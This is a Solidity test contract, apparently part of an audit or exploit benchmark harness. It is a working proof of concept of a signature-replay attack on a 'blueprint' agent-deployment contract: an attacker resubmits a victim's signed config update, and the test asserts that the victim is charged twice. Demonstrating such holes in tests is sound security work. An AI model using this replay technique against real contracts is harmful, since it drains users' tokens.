// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        // Configure payment token and update cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100);

        // Fund victim and approve protocol (normal setup).
        mockToken.mint(victim, 1000);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register before any funds move.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates an agent and a worker picks up the deployment request.
        bytes32 pid = keccak256("replay-project");
        string memory proposal = "proposal";
        string memory serverURL = "server";
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(pid, proposal, address(0), serverURL, address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Victim signs the update config message.
        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Victim submits the legitimate update, paying once.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, updatedConfig, sig);
        uint256 afterFirst = mockToken.balanceOf(victim);

        // Attacker account B replays the same signature and arguments.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, updatedConfig, sig);

        uint256 afterReplay = mockToken.balanceOf(victim);
        assertEq(afterFirst - afterReplay, 100, "replay did not charge victim again");
        assertEq(mockToken.balanceOf(feeWallet), 200, "fee wallet did not receive both payments");
    }
}
